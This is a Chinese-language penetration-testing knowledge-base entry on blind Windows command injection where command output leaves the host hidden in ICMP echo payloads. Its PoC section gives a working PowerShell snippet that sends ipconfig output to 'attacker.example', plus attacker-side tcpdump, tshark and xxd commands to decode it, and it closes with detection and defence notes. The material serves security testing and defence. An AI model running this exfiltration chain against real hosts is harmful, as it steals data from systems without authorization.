---
id: web-generic-command-injection-blind-exfil-icmp-powershell-ping
title: Windows 盲命令注入用 PowerShell Ping 对象 ICMP 外带：DontFragment + Send(ASCII 命令输出)，tshark 取 data.data 后 xxd -r -p 还原
type: scenario
domain: web
path: web/generic
technique: blind-command-injection-windows-icmp-powershell-ping-exfil
tags:
- command-injection
- blind
- exfiltration
- icmp
- powershell
- windows
- oob
- tshark
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1413
  verified_at: '2026-12-20T07:59:23+08:00'
  notes: 已对照原文与图 11 核对 PowerShell Ping 对象 ICMP 外带命令、DontFragment、tshark data.data 提取与 xxd -r -p 还原；启动缓冲 {32,87,105,110...} 对应' Win'。
url: /docs/web/generic/web-generic-command-injection-blind-exfil-icmp-powershell-ping/
draft: false
kb_aliases:
- PowerShell ICMP 外带
- NetworkInformation.Ping 外带
- Windows ICMP 通道 命令注入
- Ping Send 缓冲区 外带
- DontFragment ICMP 数据包 外带
- 盲命令注入 ICMP 外带 Windows
---

## 一句话结论

Windows 目标存在无回显的命令注入、HTTP/DNS 外带受限但放行 ICMP 时，可用 PowerShell 的 `System.Net.NetworkInformation.Ping` 对象，把命令输出（如 `ipconfig > output.txt` 的文本）转成 ASCII 字节数组，作为 `Send(host, timeout, buffer, options)` 的缓冲区随 ICMP Echo Request 负载发出；攻击者用 `tcpdump` 抓包，再用 `tshark -T fields -e data.data` 取出各包负载、`xxd -r -p` 还原原始输出。

## 原理

- `System.Net.NetworkInformation.Ping.Send(host, timeout, buffer, options)` 的 `buffer` 参数就是 ICMP Echo Request 的数据负载，内容完全由调用方控制；`([text.encoding]::ASCII).GetBytes($text)` 把命令输出文本直接转成字节放进该负载，等于把 ICMP 当单向外带通道，不需要 HTTP/DNS 出站，也不依赖页面回显。
- `PingOptions.DontFragment = $True` 置 DF 位，避免超过 MTU 时被分片（分片会让一份数据散到多个 IP 分片，抓包还原更麻烦）。
- 攻击者用 `tcpdump 'icmp and src host <victim>' -w powericmp.pcap` 只抓目标发出的 ICMP；`tshark -n -q -r powericmp.pcap -T fields -e data.data` 输出每个包负载的十六进制（冒号分隔），去掉换行和冒号后 `xxd -r -p` 还原原始字节，即命令输出文本。
- 为什么成立：许多出口防火墙只封 TCP/UDP（或只放行 DNS）而忽略 ICMP，ICMP Echo 常默认放行；ICMP 负载没有应用层协议约束，命令输出直接作为 payload 即可出境。
- 限制与边界：需要目标能执行 PowerShell（该方法的前提）；单个 ICMP 包负载受 MTU 限制（约 1.4KB 内），大输出需分多次 `Send` 或分块；ICMP 被出站策略阻断时失效。

## 触发条件

- 存在盲（无回显）Windows 命令注入，可执行 `cmd /v /c` 与 `powershell`（该方法要求 PowerShell 可用）。
- 目标到攻击者的出站 ICMP Echo Request 未被防火墙阻断。
- 攻击者能抓包并运行 `tshark`（或 Wireshark 手动看 Data 字段）。
- 命令输出能先落盘（如 `ipconfig > output.txt`）再用 `Get-Content` 读入变量。

## 利用步骤

1. 攻击者侧开始抓包：`sudo tcpdump 'icmp and src host <victim-ip>' -w powericmp.pcap`。
2. 注入命令：先把要外带的输出重定向到文本（如 `ipconfig > output.txt`），再在 `cmd /v /c "..."` 里调 PowerShell：`Get-Content` 读文本 → `([text.encoding]::ASCII).GetBytes($text)` → `New-Object System.Net.NetworkInformation.Ping` → `Send('<攻击者域名或IP>', 60000, $sendbytes, $PingOptions)`。
3. 停止抓包后在攻击者侧提取：`tshark -n -q -r powericmp.pcap -T fields -e data.data | tr -d '\n' | tr -d ':'` 得到 hex，前面加 `0x`，`xxd -r -p` 还原。
4. 输出较大时拆成多段、多次 `Send`，或按分块在攻击端按序拼接。

## PoC

```powershell
# 注入的 PowerShell 片段（可由 cmd /v /c "ipconfig > output.txt && powershell ..." 串起）
$text = Get-Content output.txt
$ICMPClient = New-Object System.Net.NetworkInformation.Ping
$PingOptions = New-Object System.Net.NetworkInformation.PingOptions
$PingOptions.DontFragment = $True
$sendbytes = ([text.encoding]::ASCII).GetBytes($text)
$ICMPClient.Send('attacker.example', 60 * 1000, $sendbytes, $PingOptions)
```

```bash
# 攻击者侧
sudo tcpdump 'icmp and src host <victim-ip>' -w powericmp.pcap
echo "0x$(tshark -n -q -r powericmp.pcap -T fields -e data.data | tr -d '\n' | tr -d ':')" | xxd -r -p
```

说明：仅用于授权测试。抓到的 Echo Request 负载以 ASCII 开头（如 `32 87 105 110 100 111 119 115 ...` 即 `" Windows..."`），tshark 还原后就是 `ipconfig` 的 `Windows IP Configuration...` 输出。

## 变体与关联

- 同通道 Linux 版：[[web-generic-command-injection-blind-exfil-icmp-ping-p]]（`xxd -p -c 16` 切 16 字节 hex 行，逐行 `ping -p` 把片段塞进 ICMP 负载，抓包按序拼接）。
- 变体：`SendPingAsync`、不带 options 的 `Send(host, timeout, buffer)` 重载；把输出直接放进变量（不经文件）的 `Get-Content`/管道；大文件分块多次 `Send`。
- 关联：[[pentest-c2-windows-forf-nslookup-token-label-dns-exfil-responder]]（DNS 通道）、[[web-generic-command-injection-blind-exfil-wget]]（HTTP 通道）。
- 边界：目标禁用 PowerShell、或防火墙丢弃出站 ICMP 时通道失效，需换 DNS/HTTP 通道。

## 检测与防御

- 检测：PowerShell 进程命令行出现 `NetworkInformation.Ping`、`DontFragment`、`GetBytes`；主机在短时间内向同一外部地址发出携带大段可读 ASCII 负载的 ICMP Echo Request；IDS/NDR 发现 ICMP 负载非固定/非标准模式。
- 防御：出站防火墙默认拒绝 ICMP（仅按需放行）；限制可执行 PowerShell 与 cmd 的进程；修复命令注入（参数化、避免拼 shell）；出站仅放行必要协议并做日志审计。
